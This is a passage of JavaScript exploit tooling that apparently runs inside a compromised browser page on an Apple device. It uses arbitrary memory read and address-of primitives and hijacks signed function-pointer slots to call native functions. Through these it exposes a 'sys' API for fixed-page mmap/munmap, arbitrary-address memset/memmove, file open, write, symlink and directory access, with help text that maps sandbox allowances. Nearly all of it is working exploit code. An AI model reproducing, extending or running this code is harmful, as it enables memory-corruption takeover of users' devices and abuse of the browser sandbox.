           -1, 0) under MAP_FIXED: one anonymous RW page.  Validate (never
           silently ignore) an opts field that asks for anything else. */
        opts = opts || {};
        function isOpt(v, n) { return v == null || Number(v) === n; }
        if (opts.fixed === false || opts.fixed === 0)
          return { ok: false, e: "fixed", fixed: false, restored: false,
                   note: "only a FIXED mapping exists: opts.fixed must be true" };
        if (!isOpt(opts.len, 0x4000))
          return { ok: false, e: "len", restored: false,
                   note: "len is fixed at 0x4000 (one 16KB page)" };
        if (!isOpt(opts.prot, 3))
          return { ok: false, e: "prot", restored: false,
                   note: "prot is fixed at 3 (RW; no exec)" };
        if (!isOpt(opts.flags, 0x1012))
          return { ok: false, e: "flags", restored: false,
                   note: "flags are fixed at 0x1012 (PRIVATE|ANON|FIXED)" };
        if (!isOpt(opts.fd, -1))
          return { ok: false, e: "fd", restored: false,
                   note: "fd is fixed at -1 (anonymous)" };
        if (!isOpt(opts.off, 0))
          return { ok: false, e: "off", restored: false,
                   note: "off is fixed at 0" };
        if (opts.exec || opts.jit || opts.shared || opts.cache || opts.tags ||
            opts.mapSharedCache)
          return { ok: false, e: "unsupported", restored: false,
                   note: "no exec/JIT/shared-cache/file/tags: one anonymous " +
                         "RW fixed page only" };
        var P = null, SS = S, qInv = null, qDA = null, qMv = null,
            qMs = null, qWr = null, sAddr = null, ctxAddr = null,
            regBase = null, snapshotTaken = false, restored = false,
            flag = null, err = null, callXe = null, setOk = false,
            restoreErr = null;
        var MASK = 0x7fffffffffn, REG_ONCE = 0x1e66b51f0n;
        var WRAP_SLOT = 0x1ef4cbd38n, WRAP_TGT = 0x1d74ce2ccn,
            WRAP_Q0 = 0xa9be4ff4d503237fn;
        var INV_SLOT = 0x1ebecba28n, INV_TGT = 0x1abde7cd8n,
            INV_Q0 = 0xa9bd57f6d503237fn;
        var DA_SLOT = 0x1e8fe5fc8n, DA_TGT = 0x184191238n,
            DA_Q0 = 0xb40000c8f9400008n;
        var MV_SLOT = 0x1e9c0cc78n, MV_TGT = 0x18c377fa0n;
        var MS_SLOT = 0x1e9c0cc88n, MS_TGT = 0x18c377940n;
        var OFF_ENTRY = 0x00, OFF_CTX = 0x80, OFF_SNAP = 0x180,
            OFF_NEW = 0x1c0, OFF_CHK = 0x200, OFF_VER = 0x240;
        function mpHx(v) { return "0x" + BigInt(v).toString(16); }
        function mpSetQ(off, v) {
          v = BigInt(v) & 0xffffffffffffffffn;
          for (var j = 0; j < 8; j++) MAPS8[off + j] = Number((v >> BigInt(8 * j)) & 0xffn);
        }
        function mpGetQ(off) {
          var q = 0n; for (var j = 0; j < 8; j++) q |= BigInt(MAPS8[off + j]) << BigInt(8 * j);
          return q;
        }
        function mpHex(off, n) {
          var s = ""; for (var i = 0; i < n; i++)
            s += (MAPS8[off + i] < 16 ? "0" : "") + MAPS8[off + i].toString(16);
          return s;
        }
        try {
          P = window.__pg;
          if (!P || P.g !== 1) return { ok: false, e: "no-pg", restored: false };
          SS = BigInt(P.S);
          if (typeof R !== "function" || typeof A !== "function" || !X)
            return { ok: false, e: "noprim", restored: false };
          if (typeof addr === "number") {
            if (!isFinite(addr)) return { ok: false, e: "addr", restored: false };
            addr = BigInt(Math.trunc(addr));
          } else if (typeof addr !== "bigint") {
            return { ok: false, e: "addr", restored: false };
          }
          if (addr <= 0n || (addr & 0x3fffn) !== 0n)
            return { ok: false, e: "align", restored: false };
          var cell = A(MAPS8), vec = R(cell + 0x10n);
          sAddr = (vec == null) ? null : (vec & 0x00ffffffffffffffn);
          if (sAddr == null || (sAddr & 7n) !== 0n)
            return { ok: false, e: "scratch", restored: false };
          regBase = REG_ONCE + SS;
          ctxAddr = sAddr + BigInt(OFF_CTX);
          qInv = R(INV_SLOT + SS); qDA = R(DA_SLOT + SS);
          qMv = R(MV_SLOT + SS); qMs = R(MS_SLOT + SS); qWr = R(WRAP_SLOT + SS);
          var gateOk = qInv != null && (qInv & MASK) === INV_TGT + SS &&
                       rdQ(INV_TGT + SS) === INV_Q0 &&
                       qDA != null && (qDA & MASK) === DA_TGT + SS &&
                       rdQ(DA_TGT + SS) === DA_Q0 &&
                       qMv != null && (qMv & MASK) === MV_TGT + SS &&
                       qMs != null && (qMs & MASK) === MS_TGT + SS &&
                       qWr != null && (qWr & MASK) === WRAP_TGT + SS &&
                       rdQ(WRAP_TGT + SS) === WRAP_Q0;
          if (!gateOk) return { ok: false, e: "gate", restored: false };
          MAPS8.fill(0, 0, 0x280);
          var entryAddr = sAddr + BigInt(OFF_ENTRY);
          mpSetQ(OFF_ENTRY, 0n); mpSetQ(OFF_ENTRY + 8, M);
          mpSetQ(OFF_ENTRY + 16, ctxAddr);
          mpSetQ(OFF_NEW, 0xffffffffffffffffn); mpSetQ(OFF_NEW + 8, 0n);
          mpSetQ(OFF_NEW + 16, entryAddr); mpSetQ(OFF_NEW + 24, 1n);
          mpSetQ(OFF_NEW + 32, 1n);
          var rSnap = rec3Call(qInv, qDA, qMv, sAddr + BigInt(OFF_SNAP), regBase, 0x28n);
          if (rSnap.e)
            return { ok: false, e: "snap", xe: rSnap.e, addr: mpHx(addr),
                     ctx: mpHx(ctxAddr), restored: false };
          snapshotTaken = true;
          var r1 = rec3Call(qInv, qDA, qMs, regBase, 0xffn, 8n);
          var r2 = r1.e ? r1 : rec3Call(qInv, qDA, qMv, regBase + 8n,
                                      sAddr + BigInt(OFF_NEW + 8), 0x20n);
          if (!r2.e) {
            var rChk = rec3Call(qInv, qDA, qMv, sAddr + BigInt(OFF_CHK), regBase, 0x28n);
            setOk = !rChk.e && mpHex(OFF_CHK, 0x28) === mpHex(OFF_NEW, 0x28);
            if (setOk) {
              var rWrap = rec3Call(qInv, qDA, qWr, 0n, addr, 0n);
              callXe = rWrap.e ? ("e:" + rWrap.e) : (rWrap.xe || "");
              if (!rWrap.e) flag = MAPS8[OFF_CTX + 0x50];
            }
          }
        } catch (e) {
          err = String(e && e.message || e).slice(0, 160);
        } finally {
          if (snapshotTaken) {
            try {
              var rRestore = rec3Call(qInv, qDA, qMv, regBase, sAddr + BigInt(OFF_SNAP), 0x28n);
              var rVer = rec3Call(qInv, qDA, qMv, sAddr + BigInt(OFF_VER), regBase, 0x28n);
              restored = !rRestore.e && !rVer.e &&
                         mpHex(OFF_VER, 0x28) === mpHex(OFF_SNAP, 0x28);
              if (!restored) restoreErr = (rRestore.e || rVer.e || "mismatch");
            } catch (e2) {
              restoreErr = String(e2 && e2.message || e2).slice(0, 120);
              restored = false;
            }
          } else {
            /* snapshotTaken === false: no registry restore was performed, so
               never claim restored:true */
            restored = false;
          }
        }
        if (err) {
          var oErr = { ok: false, e: "throw", m: err, addr: mpHx(addr),
                       ctx: mpHx(ctxAddr), flag: flag, restored: restored };
          if (restoreErr) oErr.restoreErr = String(restoreErr);
          return oErr;
        }
        if (!setOk) {
          var oSet = { ok: false, e: "set", xe: callXe, addr: mpHx(addr),
                       ctx: mpHx(ctxAddr), flag: flag, restored: restored };
          if (restoreErr) oSet.restoreErr = String(restoreErr);
          return oSet;
        }
        if (callXe && callXe.indexOf("e:") === 0) {
          var oCall = { ok: false, e: "call", xe: callXe, addr: mpHx(addr),
                        ctx: mpHx(ctxAddr), flag: flag, restored: restored };
          if (restoreErr) oCall.restoreErr = String(restoreErr);
          return oCall;
        }
        /* RESEARCH.md §1.5.2: success requires BOTH the mapping flag and a
           verified registry restore.  A flag===1 map whose cleanup failed is
           a fatal restore error, never ok:true, and is never tracked. */
        if (restored !== true || restoreErr)
          return { ok: false, e: "restore", addr: mpHx(addr),
                   ctx: mpHx(ctxAddr), flag: flag, restored: restored,
                   restoreErr: String(restoreErr || "not-restored") };
        var out = { ok: flag === 1, addr: mpHx(addr), ctx: mpHx(ctxAddr),
                    flag: flag, restored: restored };
        if (callXe) out.xe = callXe;
        if (flag !== 1) {
          out.e = "map";
          out.note = "mapping flag was not 1 (kernel/wrapper refused)";
        }
        return out;
      }
      /* every result (success or refusal) carries the fixed mapping
         semantics; a refusal that already set a field keeps it (e.g. the
         fixed:false error).  RESEARCH.md §1.5.2: a page is recorded in MAPPED
         only when ok===true AND restored===true AND there is no restoreErr. */
      function mapFixed(addr, opts) {
        var r = mapFixedInner(addr, opts);
        if (r && typeof r === "object") {
          if (r.len === undefined) r.len = 0x4000;
          if (r.prot === undefined) r.prot = 3;
          if (r.flags === undefined) r.flags = 0x1012;
          if (r.fixed === undefined) r.fixed = true;
          if (r.ok === true && (r.restored !== true || r.restoreErr)) {
            r.ok = false;
            if (!r.e) r.e = "restore";
            if (!r.restoreErr) r.restoreErr = "not-restored";
          }
          if (typeof r.addr === "string") {
            if (r.ok === true && r.restored === true && !r.restoreErr) {
              MAPPED[r.addr] = { addr: r.addr, len: 0x4000,
                                 ctx: (r.ctx == null) ? null : r.ctx };
            }
            r.mapped = Object.prototype.hasOwnProperty.call(MAPPED, r.addr);
            r.mappedPages = mappedList();
          } else if (r.ok !== true) {
            r.mapped = false;
          }
        }
        return r;
      }
      /* compatibility name: fixed is forced true, everything else is
         validated exactly like sys.mmap */
      function mapPage(addr, opts) {
        var o = {}, k;
        if (opts) for (k in opts) o[k] = opts[k];
        o.fixed = true;
        return mapFixed(addr, o);
      }
      /* RESEARCH.md §1.5.3: gate + call _munmap for a page this API mapped.
         _munmap(slot 0x1e84fc4d0 -> 0x237efe344+S) has x0=addr, x1=len and
         code q0 0xa9be4ff4d503237f; the target is 4-mod-8 so rdQ reads it. */
      var MUNMAP_TAB = TBL.munmap || null;
      function muInfo() {
        var d = MUNMAP_TAB, q = null, code = null, cok = null, want = null,
            ok = false, slot = 0n, cmask = 0xffffffffffffffffn;
        if (d) {
          slot = BigInt(d.slot);
          want = BigInt(d.target) + S;
          if (d.cmask != null) cmask = BigInt(d.cmask);
          q = R(slot + S);
          if (q != null && (q & M) === want) {
            try { code = rdQ(want); } catch (x) { code = null; }
            if (d.code != null)
              cok = code != null && (code & cmask) === BigInt(d.code);
          }
          ok = q != null && (q & M) === want &&
               (d.code == null || cok === true);
        }
        return { name: "_munmap", slot: d ? hxq(slot) : null,
                 target: d ? hxq(BigInt(d.target)) : null, S: hxq(S),
                 qword: hxq(q), masked: q == null ? null : hxq(q & M),
                 want: hxq(want),
                 align: d ? Number(BigInt(d.target) & 7n) : null,
                 code: code == null ? null : hxq(code & cmask),
                 codeWant: (d && d.code != null) ? hxq(BigInt(d.code)) : null,
                 ok: ok };
      }
      function munmapPage(addr, opts) {
        opts = opts || {};
        var a;
        if (typeof addr === "bigint") a = addr;
        else if (typeof addr === "number") {
          if (!isFinite(addr))
            return { ok: false, e: "addr", len: 0x4000, mapped: false,
                     removed: false };
          a = BigInt(Math.trunc(addr));
        } else if (typeof addr === "string" &&
                   /^(0x[0-9a-f]+|\d+)$/i.test(addr.trim())) {
          a = BigInt(addr.trim());
        } else {
          return { ok: false, e: "addr", len: 0x4000, mapped: false,
                   removed: false };
        }
        if (a <= 0n || (a & 0x3fffn) !== 0n)
          return { ok: false, e: "align", len: 0x4000, mapped: false,
                   removed: false,
                   note: "addr must be a positive 16KB-aligned page" };
        var key = "0x" + a.toString(16);
        var curMapped = Object.prototype.hasOwnProperty.call(MAPPED, key);
        var allowedOpts = { len: 1, dry: 1 }, okopt;
        for (okopt in opts)
          if (Object.prototype.hasOwnProperty.call(opts, okopt) &&
              !allowedOpts[okopt])
            return { ok: false, e: "unsupported", opt: okopt, addr: key,
                     len: 0x4000, mapped: curMapped, removed: false };
        if (opts.len != null && Number(opts.len) !== 0x4000)
          return { ok: false, e: "len", addr: key, len: 0x4000,
                   mapped: curMapped, removed: false,
                   note: "len is fixed at 0x4000 (one 16KB page)" };
        if (!curMapped)
          return { ok: false, e: "untracked", addr: key, len: 0x4000,
                   mapped: false, removed: false,
                   note: "only pages mapped by sys.mmap/sys.mapPage may be unmapped" };
        var prot = protectedRange(a);
        if (prot)
          return { ok: false, e: "protected", range: prot, addr: key,
                   len: 0x4000, mapped: true, removed: false,
                   verified: false, verification: "refused", attempted: false,
                   called: false,
                   note: "refusing critical/shared-cache/TPRO/permanent address" };
        /* RESEARCH.md §1.5.2: a prior call whose completion could not be
           verified leaves the page tracked; fail closed on a repeat rather
           than issuing a second _munmap on unknown state. */
        if (MAPPED[key] && MAPPED[key].munmap === "unverified")
          return { ok: false, e: "unverified", addr: key, len: 0x4000,
                   mapped: true, removed: false, verified: false,
                   verification: "unverified", attempted: false,
                   called: false, wasMapped: true,
                   note: "previous _munmap call was unverified; refusing a " +
                         "second call (page remains tracked)" };
        var gi = muInfo();
        var gInv = jscInfo("invoke");
        var qDA = R(0x1e8fe5fc8n + S);
        var gDA = qDA != null && (qDA & M) === 0x184191238n + S &&
                  rdQ(0x184191238n + S) === 0xb40000c8f9400008n;
        var gates = { munmap: gi.ok, invoke: gInv.ok, DA: gDA };
        if (!gi.ok || !gInv.ok || !gDA) {
          return { ok: false, e: "gate",
                   at: !gi.ok ? "_munmap" : (!gInv.ok ? "invoke" : "DA"),
                   addr: key, len: 0x4000, mapped: true, removed: false,
                   verified: false, verification: "refused", attempted: false,
                   called: false,
                   gates: gates, gate: !gi.ok ? gi : (!gInv.ok ? gInv : null) };
        }
        if (opts.dry === true) {
          return { ok: true, dry: true, addr: key, len: 0x4000,
                   mapped: true, removed: false, verified: false,
                   verification: "dry", attempted: false, called: false,
                   gates: gates,
                   plan: { kind: "munmap", addr: key, len: 0x4000,
                           x0: key, x1: "0x4000", x2: "0x0",
                           slot: gi.slot, target: gi.target,
                           code: gi.code, gates: gates } };
        }
        var qInv = R(BigInt(JSC_TAB.invoke.slot) + S);
        var qMu = R(BigInt(MUNMAP_TAB.slot) + S);
        var r = rec3Call(qInv, qDA, qMu, a, 0x4000n, 0n);
        var xe = r.e ? ("e:" + r.e) : (r.xe || "");
        if (r.e || xe !== "")
          return { ok: false, e: "call", xe: xe, addr: key, len: 0x4000,
                   mapped: true, removed: false, verified: false,
                   verification: "call-error", attempted: true,
                   called: true, gates: gates };
        /* RESEARCH.md §1.5.2: REC-3 site-N discards _munmap's x0 return; there
           is no vm_region/mach_vm_region wrapper or slot in the generated
           glue, and Segmenter only reports whether the walk threw.  A clean
           walk therefore proves call completion, NOT unmapping.  Never
           claim removed:true from it; keep the page tracked and mark the
           attempt unverified (a repeat fails closed as e:'unverified'). */
        if (MAPPED[key]) MAPPED[key].munmap = "unverified";
        return { ok: false, called: true, attempted: true, xe: "",
                 addr: key, len: 0x4000, mapped: true, removed: false,
                 verified: false, verification: "unverified",
                 wasMapped: true, gates: gates,
                 note: "gated call returned without an exception; unmapping " +
                       "is UNVERIFIED (REC-3 discards x0; no vm_region check)" };
      }
      MAPAPI = { mapFixed: mapFixed, mapPage: mapPage,
                 munmapPage: munmapPage, muInfo: muInfo,
                 mappedList: mappedList };
      return MAPAPI;
    }
    var sysMmap = safe(function (addr, opts) { return getMapApi().mapFixed(addr, opts); });
    var sysMunmap = safe(function (addr, opts) { return getMapApi().munmapPage(addr, opts); });
    var HELP = {
      doc: ("interactive native-call API on the held page (nc124).  Every " +
            "call plants the proven row shape on a fresh Segmenter " +
            "iterator, fires one bounded site-N burst (27-28 steps), and " +
            "reads back through JS elements.  No heal, never spins.  " +
            "Blocked/unsound: openat (x2 pinned O_WRONLY), opendir " +
            "(the 32-bit DIR* sink; use the forged-DIR opendir/readdir/" +
            "listdir API instead), pread (the offset is x3), fchown " +
            "(the gid is x2), getentropy/getpid (no IA slot -- urandom " +
            "serves entropy), " +
            "dup2/pipe/socket/spawn (no slot + no sandbox allow)."),
      identity: "sys.geteuid()/getuid()/getgid()/getegid() -> number (the site-A TG11 sink; the durable 501 recipe)",
      stat: "sys.stat64(path) -> {mode(0o), modeHex, size, uid, gid, ino, birth, mtime, birthIso, mtimeIso, nlink} (direct <=15B / pivot staged; element readback)",
      fstat: "sys.fstat64(fd) -> the same object",
      cwd: "sys.getcwd() -> string (pivot, buf h+0x300 size 0x400)",
      access: "sys.access(path, mode) -> {of, ck2} -- mode MUST be 0 (F_OK): first() pins x1=0.  mode!=0 -> {e:'mode'} (use the capability probes)",
      probe: "sys.probe(path, flags, opts?) -> {denied, fd, nm, ino} -- a real open(2) capability probe (W_OK=0x1000001, O_EXEC=0x41000000); opts.keep keeps the fd",
      open: "sys.open(path, flags, opts?) -> {fd, nm} -- O_CREAT (0x200) is refused unless opts.create AND the path is the container tmp",
      close: "sys.close(fd) -> {closed} (verified by fstat)",
      read: "sys.read(fd, n) -> {bytes, hex, offs} -- n sample bytes (x2=1: the k-th byte of each burst at offset cum(K)-1)",
      write: "sys.write(fd, str) -> {n} -- 1 byte per call; fd>=3 only",
      lseek: "sys.lseek(fd, delta) -> {n} -- SEEK_CUR, delta >= 0 (a negative qword is a NaN double the primitives refuse)",
      mutate: "sys.unlink/rmdir(path), sys.mkdir(path, mode), sys.chmod(path, mode) -- GUARDED to the PluginKit container tmp (else {e:'guard'})",
      readlink: "sys.readlink(path) -> {linked, ch, byte} -- the 1-BYTE probe (the rung pins x2=1): ONE target byte, not the full target; a surviving sentinel = {linked:false} (a dir answers EINVAL)",
      writev: "sys.writev(fd, str) -> {ok, wrote, size} -- THE write capability (the sandbox allows writev where the plain write is denied on Air); the iovec {base,len} is staged, iovcnt=1 = the rung's x2 pin; OWNED fds only; verified through the fstat size",
      mkstemp: "sys.mkstemp(template?) -> {fd, path, fds} -- the FULL chain: the kernel renders the XXXXXX suffix into the staged buffer, the readback is the name, then stat64 it, fd-scan 3..40 by ino, keep m[0] (OWNED), close m[1..]; template defaults to <tmpRoot>/ncmkXXXXXX and must pass the tmp guard",
      mkdtemp: "sys.mkdtemp(tmpl?) -> {path} -- the same render, no fd (the _mkdtemp cell: RESEARCH.md §4.4.2 MEASURED 0x2714220a8->0x187f2091c for 24A437 too)",
      rename: "sys.rename(from, to) -> {ok} -- BOTH paths guarded to the tmp; x0 = the staged from (h+0x200), x1 = the staged to (h+0x300); verified by the stat pair",
      fchmod: "sys.fchmod(fd, mode) -> {ok, mode} -- OWNED fds only; mode 0 refused (a zero store is dropped); verified through the fstat readback",
      ftruncate: "sys.ftruncate(fd, len) -> {ok, size, n} -- OWNED fds only (the _ftruncate cell: RESEARCH.md §4.4.2 MEASURED); len 0 refused (a zero store is dropped: ftruncate-to-0 is unreachable in this shape); verified through the fstat size.  NOTE: the sandbox DENIES ftruncate on Air -- {ok:false} there is the denial reading",
      urandom: "sys.urandom(n<=64) -> {hex, offs} (entropy bytes at their file offsets)",
      hosts: "sys.hosts(maxOps<=96) -> {size, ino, samples:[{off,ch}]} (the content is SAMPLED: x2=1 pins one captured byte per 27-ish burst)",
      status: "sys.status() -> {S, slots, bad, tmp, mappedPages, munmap}",
      mapPage: "sys.mapPage(addr, opts?) -> the sys.mmap result with fixed forced true (compatibility alias) -- SpotlightIndex one-page MAP_FIXED anon RW map; snapshots and restores registry globals 0x1e66b51f0..+0x210 exactly; fail-safe; ok:true requires flag===1 AND restored===true with no restoreErr (restore failure -> {ok:false,e:'restore',flag,restored:false,restoreErr} and NOT tracked); only ok&&restored maps are tracked in mappedPages and may be passed to sys.munmap; do NOT target TPRO/shared-cache/permanent pages",
      mmap: "sys.mmap(addr, opts?) -> {ok, addr, len:0x4000, prot:3, flags:0x1012, fixed:true, ctx, flag, restored, mapped, mappedPages} -- ONE fixed anonymous RW 16KB page via the signed SpotlightIndex wrapper 0x1d74ce2cc+S (x1 = 16KB-aligned addr, REC-3 site-N -> invoke -> D-A chain); fd=-1, off=0; registry globals snapshotted/restored exactly in finally.  ok:true requires BOTH flag===1 and restored===true with no restoreErr; if flag===1 but restoration failed the result is {ok:false, e:'restore', flag:1, restored:false, restoreErr} and the address is NOT added to window.__ncMappedPages.  NOT a general mmap: opts.fixed must not be false; len/prot/flags/fd/off must be 0x4000/3/0x1012/-1/0; exec/JIT/shared-cache/file/tags are refused.  TPRO/shared-cache/permanent pages are refused by the kernel (and can be left damaged): use a runtime gap.  Only ok&&restored maps are tracked in window.__ncMappedPages (opts.keep is accepted; every tracked map is eligible for sys.munmap)",
      mmapFixed: "sys.mmapFixed(addr, opts?) -- alias of sys.mmap (one fixed page)",
      munmap: "sys.munmap(addr, opts?) -> {ok:false, called:true, attempted:true, xe:'', addr, len:0x4000, mapped:true, removed:false, verified:false, verification:'unverified', wasMapped:true, gates} on a clean call -- unmap ONE tracked 16KB page via _munmap slot 0x1e84fc4d0 -> 0x237efe344+S (x0=addr, x1=0x4000, x2=0; code q0 0xa9be4ff4d503237f; REC-3 site-N -> invoke -> D-A chain).  Only addresses successfully mapped by sys.mmap/sys.mapPage are allowed (untracked -> {e:'untracked'}); critical/shared-cache/TPRO/permanent ranges are refused ({e:'protected'}); addr must be 16KB-aligned and opts.len (if given) must be 0x4000; opts.dry returns the gated plan without calling (verified:false, verification:'dry').  REC-3 discards _munmap's x0 and the glue has no vm_region/mach_vm_region check, so a clean walk proves CALL COMPLETION ONLY, never unmapping: removed is always false, verified is false, the page stays tracked marked unverified, and a repeat fails closed ({e:'unverified'}) without a second call",
      munmapFixed: "sys.munmapFixed(addr, opts?) -- alias of sys.munmap (tracked fixed page only; call-completion/unverified semantics)",
      munmapFixed: "sys.munmapFixed(addr, opts?) -- alias of sys.munmap (tracked fixed page only)",
      munmapGate: "sys.munmapGate() -> {name:'_munmap', slot, target, S, qword, masked, want, align, code, codeWant, ok} -- read the live _munmap slot qword (+S), mask 0x7fffffffff, compare target+S AND the code prefix at the 4-mod-8 target",
      gate: "sys.gate(name) -> {name, slot, target, qword, masked, want, ok} -- read the live slot qword (+S), mask 0x7fffffffff, compare target+S (P0 read-only gate evidence)",
      jscGate: "sys.jscGate(name) -> {name, slot, target, qword, masked, want, code, codeWant, ok} -- the __jsc_ops/invoke cell gate (invoke, memfill, memcopy, noop, dispatch): masked target AND instruction prefix at the target",
      memset: "sys.memset(dst, value, count, opts?) -> {ok, xe, kind, plan, read, match} -- __jsc_ops operationMemoryFill = memset(dst, value, count) through the ANE invoke; dst is BigInt/number/0xhex/decimal or 'h+0xNN' (the chunk); every cell is gated live and the two-dispatch shape (bit1=1) avoids the _free(dst) tail; dst+0x40 must be readable+writable (the callee cell); count <= 0x100000; opts.dry returns the gated plan without calling",
      memmove: "sys.memmove(dst, src, count, opts?) -> {ok, xe, kind, plan, read} -- __jsc_ops operationMemoryCopy = memmove(dst, src, count); same gates, shape and limits as memset (no match field: the copy is not pattern-checkable)",
      opendir: "sys.opendir(path) -> {id, dir, path, fd, ino, nm, closed} -- stat64 dir check + open(path, O_RDONLY|O_CLOEXEC), fd scan 3..40 by ino, keep one fd, close the burst's rest.  The DIR is FORGED in our chunk; never _closedir",
      readdir: "sys.readdir(id) -> {dir, entries:[{name,type,typeNum,ino,seekoff,namlen,reclen}], count, raw, done, batch, k, size, basep, gap} -- one forged-_dirdesc + pivot _readdir(getdirentries64) burst; entries land in dd_buf/dd_size",
      closedir: "sys.closedir(id) -> {closed, dir, fd} -- _close(fd) only (never _closedir on the forged DIR)",
      listdir: "sys.listdir(path, opts?) -> {path, entries, count, batches, done, gap} -- opendir + readdir loop + closedir; opts.maxBatches (<=256), opts.dot",
      readdirFd: "sys.readdirFd(fd, opts?) -> the low-level forged-DIR _readdir(fd) (no open/close; fd=-1 is the fail-closed dry probe: size 0, basep null)",
      parseDirents: "sys.parseDirents(bytes, size?, opts?) -> {entries, count, raw, used} -- the pure Darwin dirent64 parser over a synthetic byte array",
      statfs: "sys.statfs(path, opts?) -> the decoded Darwin struct statfs (2168 B): {bsize, iosize, blocks, bfree, bavail, files, ffree, fsid:[a,b], fsidHex, owner, type, flags, flagsHex, flagsList, fssubtype, fstypename, mntonname, mntfromname, flagsExt, reserved, path, n}; opts.raw adds rawHex. Fail-closed {e:'failed'} when the buffer stays zero",
      fstatfs: "sys.fstatfs(fd, opts?) -> the same decoded struct statfs for an open fd (adds fd)",
      mounts: "sys.mounts(paths?, opts?) -> {count, mounts:[statfs...], errors:[{path,e}]} deduped by f_mntonname (default paths: /, /private/var, /private/preboot, /System/Cryptexes/OS, /dev, /private/tmp)",
      parseStatfs: "sys.parseStatfs(bytes, opts?) -> pure little-endian Darwin struct statfs decoder over a synthetic 2168-byte array",
      dup: "sys.dup(fd) -> {fd, fds, nm, closed, closedFds, src, ino, size, mode, n} -- pivot _dup(fd,1) burst diffed by pre/post fstat64 scan 3..40; keeps/owns one new fd and closes the burst extras with _close",
      mkpath: "sys.mkpath(path, mode?) -> {kind:'mkpath', path, mode, n, ok, after, levels:[{path, ok, mode, ino}]} -- pivot _mkpath_np(path, mode) (x0 staged path, x1 mode; default 0o755, zero refused), guarded to the PluginKit container tmp; verified per level via stat64",
      notifyRegisterCheck: "sys.notifyRegisterCheck(name) -> {ok, name, token, tokenHex, n} -- pivot _notify_register_check(name, &token) with the token out-param in our chunk (C[48]); {ok:false,e:'failed'} if the sentinel survives",
      notifySetState: "sys.notifySetState(token, state) -> {ok, attempted, token, state, stateHex, n} -- pivot _notify_set_state(token, state); state must be nonzero (a zero x1 store is dropped)",
      notifyGetState: "sys.notifyGetState(token) -> {ok, token, state, stateHex, n} -- pivot _notify_get_state(token, &state); {ok:false,e:'failed'} if the sentinel survives",
      notifyPost: "sys.notifyPost(name) -> {ok, posted, n} -- pivot _notify_post(name, 1); the sandbox allowlist decides (denial is silent; return discarded)",
      /* nc129 (RESEARCH.md): fd-control cells.  The int return is discarded by
         site N, so these are SIDE-EFFECT-ONLY calls: the command/request set
         is limited to what x2 = 1 (the rung pin) can express safely. */
      fcntl: "sys.fcntl(fd, cmd, arg?) -> {kind, fd, cmd, cmdName, arg, n, attempted} -- pivot _fcntl(fd, cmd) with x2 pinned to 1: only F_SETFD(2) with arg 1, F_RDAHEAD(45) and F_NOCACHE(48); OWNED fds only; the int return is discarded, so the resulting fd flags are unreadable",
      fsync: "sys.fsync(fd) -> {kind, fd, n, attempted} -- pivot _fsync(fd); OWNED fds only; the int return is discarded (durability is verified indirectly, e.g. writev then a stable fstat size)",
      fsctl: "sys.fsctl(path, req) -> {kind, path, req, reqName, n, attempted} -- pivot _fsctl(path, req): x0 is the staged PATH (this is the path-based fsctl, not ffsctl), x2 = data = the rung's pinned 1 and x3 = options = the callee qword, so only requests that ignore both are allowed (F_RDAHEAD 45, F_NOCACHE 48, F_FULLFSYNC 51); the path is guarded to the PluginKit tmp; the int return is discarded",
      umask: "sys.umask(mask) -> {kind:'umask', mask, n} -- pivot _umask(mask).  The PREVIOUS mask is the discarded return, so the current mask is UNREADABLE and the only observable is the mode of a node created afterwards.  mask 0 is refused (a zero x0 store is dropped), i.e. the one value that could RELAX a restrictive inherited mask is unreachable in this call shape",
      symlink: "sys.symlink(target, path) -> {kind:'symlink', target, path, created, link, follow, readlink, n} -- pivot _symlink(target, path): x0 = the staged target (h+0x200), x1 = the staged link path (h+0x300).  The LINK path is guarded to the PluginKit container tmp; verified by lstat64 (S_IFLNK), stat64 (follow) and the 1-byte readlink probe.  The int return is discarded, so a sandbox denial shows as created:false (no node)",
      /* nc12x (RESEARCH.md §3.3.3 #2): the hold-time resolver keeper -- the
         page's own defuse (window.defuseResolvers: arm+heal, ds+0x158 map
         zero-first, ds+0x28, every in-document shadow scope sc+0x28), so a
         30 s eval cadence keeps new resolvers defused */
      repair: "sys.repair(opts?) -> {armed, healed, docs, cleared, sh, ds, why} -- the resolver defuse pass (window.defuseResolvers); opts.readOnly returns a read-only status probe (no arm/defuse pass, no beacon)",
      adoptFd: "sys.adoptFd(fd, opts?) -> {adopted, fd, ino, size, mode} -- claim an existing open fd into the OWNED table after fstat64 proves it exists (cross-closure live-patch recovery; opts.ino verifies the inode)",
      help: "sys.help() -> this object"
    };
    var sys = {
      help: function () { return HELP; },
      repair: safe(function (opts) {
        if (opts && opts.readOnly === true)
          return { armed: null, healed: 0, docs: 0, cleared: 0, sh: 0,
                   ds: 0, why: null, readOnly: true,
                   note: "read-only probe: defuse not run (no beacon)" };
        if (typeof window.defuseResolvers !== "function")
          return { e: "norepair", note: "window.defuseResolvers is not mounted " +
                   "(it is defined in the /pl/restored task)" };
        return window.defuseResolvers();
      }),
      mapPage: safe(function (addr, opts) { return getMapApi().mapPage(addr, opts); }),
      mmap: sysMmap,
      mmapFixed: sysMmap,
      munmap: sysMunmap,
      munmapFixed: sysMunmap,
      munmapGate: safe(function () { return getMapApi().muInfo(); }),
      status: safe(function () {
        var jsOk = [], jsBad = [], kj;
        for (kj in JSC_TAB) { if (jscInfo(kj).ok) jsOk.push(kj); else jsBad.push(kj); }
        return { S: "0x" + S.toString(16), tb: "0x" + Q.toString(16),
                 pf: "0x" + pf.toString(16), h: "0x" + h.toString(16),
                 b: "0x" + B.toString(16),
                 slots: Object.keys(SQ), bad: BAD, tmp: tmpRoot,
                 jsc: jsOk, jscBad: jsBad,
                 mappedPages: MAPAPI ? MAPAPI.mappedList() : [],
                 munmap: MAPAPI ? MAPAPI.muInfo() : { name: "_munmap", ok: false, lazy: true },
                 note: tmpRoot ? null : "no container tmp discovered: the " +
                       "destructive ops need a PluginKit tmp path (getcwd " +
                       "records it when the cwd is one)" };
      }),
      jscGate: safe(function (name) { return jscInfo(String(name)); }),
      memset: safe(function (dst, value, count, opts) {
        return memop("memset", dst, value, count, opts);
      }),
      memmove: safe(function (dst, src, count, opts) {
        return memop("memmove", dst, src, count, opts);
      }),
      gate: safe(function (name) {
        name = String(name);
        var d = SYS_TAB[name];
        if (!d) return { e: "slot", name: name };
        var q = R(BigInt(d.slot) + S);
        var m = 0x7fffffffffn;
        var slotS = "0x" + BigInt(d.slot).toString(16);
        if (d.target == null) {
          var mq = (q == null) ? null : (q & m);
          var mok = mq != null && mq >= 0x180000000n && mq < 0x4000000000n &&
                    (mq & 3n) === 0n;
